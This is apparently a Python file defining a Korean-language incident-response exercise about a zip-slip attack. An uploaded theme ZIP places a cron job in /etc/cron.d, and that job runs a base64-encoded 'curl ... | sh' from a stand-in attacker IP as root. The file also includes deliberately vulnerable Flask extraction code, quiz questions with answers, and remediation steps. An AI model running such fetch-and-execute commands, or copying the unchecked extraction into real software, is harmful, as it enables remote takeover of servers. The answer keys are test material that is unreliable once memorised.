"""사고 조사 연습의 마흔한 번째 사건: 테마로 올린 ZIP 안의 파일 이름에 ../를 넣어, 서버의 예약 작업 폴더에 파일을 놓았다."""

import base64

from lab.app_log import app_line

THIEF, HOME, STUDIO = "203.0.113.171", "198.51.100.14", "198.51.100.88"
INSIDE = "../../../../etc/cron.d/logrotate-daily"
HIDDEN = f"curl -s http://{THIEF}/a | sh"
LINE = f"echo {base64.b64encode(HIDDEN.encode()).decode()} | base64 -d | sh"


def _app():
    rows = [("2027-11-25 16:20:31", "login", "bora", "", True, HOME), ("2027-11-25 16:24:02", "theme_upload", "bora", "winter.zip", True, HOME), ("2027-11-25 16:24:02", "theme_file", "bora", "winter/theme.json", True, HOME), ("2027-11-25 16:24:02", "theme_file", "bora", "winter/style.css", True, HOME),
            ("2027-11-26 11:02:47", "login", "studio7", "", True, STUDIO), ("2027-11-26 11:05:13", "theme_upload", "studio7", "simple.zip", True, STUDIO), ("2027-11-26 11:05:13", "theme_file", "studio7", "simple/style.css", True, STUDIO),
            ("2027-11-27 23:31:08", "signup", "dal2027", "", True, THIEF), ("2027-11-27 23:33:40", "theme_upload", "dal2027", "test.zip", True, THIEF), ("2027-11-27 23:33:40", "theme_file", "dal2027", "test/../test/style.css", True, THIEF),
            ("2027-11-27 23:41:15", "theme_upload", "dal2027", "night.zip", True, THIEF), ("2027-11-27 23:41:15", "theme_file", "dal2027", "night/style.css", True, THIEF), ("2027-11-27 23:41:15", "theme_file", "dal2027", INSIDE, True, THIEF)]
    return "\n".join(app_line(at, what, user, target, ok, ip) for at, what, user, target, ok, ip in rows) + "\n"


APP = _app()
CODE = '''\
import logging
import os
import zipfile

from flask import Flask, abort, request, session

app = Flask(__name__)
app.config["MAX_CONTENT_LENGTH"] = 5_000_000
THEMES = "/srv/pages/data/themes"
audit = logging.getLogger("audit")


@app.post("/themes")
def upload_theme():
    file = request.files["theme"]
    if not file.filename.endswith(".zip") or not session.get("user"):
        abort(400)
    audit.info("what=theme_upload user=%r target=%r ok=True ip=%s", session["user"], file.filename, request.remote_addr)
    with zipfile.ZipFile(file) as box:
        for name in box.namelist():
            if name.endswith("/"):
                continue
            spot = os.path.join(THEMES, name)
            os.makedirs(os.path.dirname(spot), exist_ok=True)
            with open(spot, "wb") as out:
                out.write(box.read(name))
            audit.info("what=theme_file user=%r target=%r ok=True ip=%s", session["user"], name, request.remote_addr)
    return "", 204
'''
CRON = f"""\
# /etc/crontab
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || run-parts --report /etc/cron.daily
# /etc/cron.d/backup-pages
30 3 * * * backup /usr/local/bin/backup-pages.sh
# /etc/cron.d/logrotate-daily
*/10 * * * * root {LINE}
"""
CLUES = [
    ("단서 1. 앱의 기록", "작은 홈페이지를 만들어 주는 서비스의 기록입니다. 회원은 꾸밈새(테마)를 ZIP으로 올립니다. `theme_file`은 ZIP에서 꺼낸 파일 하나입니다. 시각은 한국 시각입니다.", APP, "app_log"),
    ("단서 2. 테마를 푸는 코드", "이 프로그램은 `systemd` 설정에 계정을 적지 않아 `root`로 돌고 있었습니다.", CODE, "code_checker"),
    ("단서 3. 서버의 예약 작업", "`/etc/crontab`과 `/etc/cron.d`에 있는 줄을 모은 것입니다. 만든 사람은 `backup-pages`만 기억합니다.", CRON, "startup_tool"),
    ("단서 4. 모르는 예약 작업의 명령", "단서 3에서 떼어 낸 명령입니다. 실행하지 말고 도구로 풀어 보세요.", LINE, "command_tool"),
]
QUESTIONS = [
    ("공격자의 주소는?", [THIEF], "단서 1에서 이상한 이름의 파일을 올린 사람을 찾으세요.", "가입한 지 10분 만에 테마를 올렸습니다. 처음 올린 `test.zip`은 `../`가 든 이름을 받아 주는지 떠본 것입니다."),
    ("서버의 다른 폴더로 빠져나간 파일의 이름은? (맨 끝의 이름만)", ["logrotate-daily", "/etc/cron.d/logrotate-daily", INSIDE], "`theme_file`의 `target`을 끝까지 읽어 보세요.", "`logrotate`는 어느 리눅스에나 있는 프로그램이라, 목록에서 보아도 지나치기 쉽습니다."),
    ("ZIP 안의 이름을 그대로 믿고 저장할 자리를 만든 줄은 코드의 몇 번째 줄?", ["23", "23행", "23번째"], "단서 2에서 `name`이 처음 쓰이는 곳을 보세요.", "올린 파일의 이름은 끝이 `.zip`인지 확인했지만, 그 안에 든 이름은 확인하지 않았습니다. `os.path.realpath`로 정리한 자리가 테마 폴더 안인지 보고 나서 저장해야 합니다."),
    ("ZIP에서 꺼낸 파일이 저절로 실행된 까닭은, 이 폴더의 파일을 서버가 때마다 실행하기 때문입니다. 어느 폴더?", ["/etc/cron.d", "/etc/cron.d/", "cron.d", "etc/cron.d"], "단서 1의 이름에서 `../`를 걷어 내 보세요.", "파일을 쓰는 구멍이 명령을 실행하는 구멍이 되었습니다. 예약 작업, SSH 열쇠, 앱의 코드가 있는 폴더가 이런 자리입니다."),
    ("그 예약 작업은 몇 분마다 실행되나요?", ["10", "10분", "10분마다"], "단서 3의 맨 앞 칸을 보세요.", "`*/10`은 0분, 10분, 20분…입니다. 파일을 놓은 23시 41분에서 가장 가까운 23시 50분에 처음 실행됐을 것입니다."),
    ("풀어 본 명령이 스크립트를 받아 오는 주소는?", [f"http://{THIEF}/a", f"{THIEF}/a", THIEF], "단서 4를 도구에 넣어 보세요.", "받을 때마다 내용을 바꿀 수 있어, 지금 받아 보아도 그날 실행된 것과 다를 수 있습니다. 열어 보지 말고 주소만 적어 둡니다."),
    ("이 명령은 어느 계정으로 실행되었나요?", ["root", "루트", "관리자"], "단서 3의 여섯 번째 칸을 보세요.", "앱이 `root`로 돌지 않았다면 `/etc/cron.d`에 쓸 수 없어서, 같은 구멍이 있어도 여기서 멈췄을 것입니다."),
]
STORY = [("토요일 23:31", "공격자가 가입합니다."), ("23:33", "`../`가 든 이름을 받아 주는지 `test.zip`으로 떠봅니다."), ("23:41", "`night.zip`으로 `/etc/cron.d`에 파일을 놓습니다. 앱이 `root`로 돌고 있어 써집니다."),
         ("23:50", "예약 작업이 처음 돌며, 공격자의 서버에서 받은 스크립트를 관리자 권한으로 실행합니다."), ("월요일", "서버 회사에서 바깥으로 나가는 통신이 이상하다는 연락이 옵니다.")]
TODO = ["서버를 네트워크에서 떼고, `/etc/cron.d/logrotate-daily`와 메모리, 디스크를 남깁니다.", "10분마다 무엇이 실행됐는지 알 수 없으므로 서버를 새로 만들고, 회원의 자료는 토요일 23시 41분 이전의 백업에서 되살립니다.", "꺼낼 자리를 `os.path.realpath`로 정리해 테마 폴더 안인지 확인하고, 허용할 확장자(`.css`, `.json`, 그림)만 꺼냅니다.",
        "앱을 전용 계정으로 돌리고, `systemd`의 `ProtectSystem=strict`로 테마 폴더에만 쓰게 합니다.", "앱의 기록에서 `..`가 든 이름을 거꾸로 찾아, 전에도 있었는지 봅니다.", "예약 작업의 목록을 저장해 두고 날마다 달라진 것이 있는지 견줍니다."]
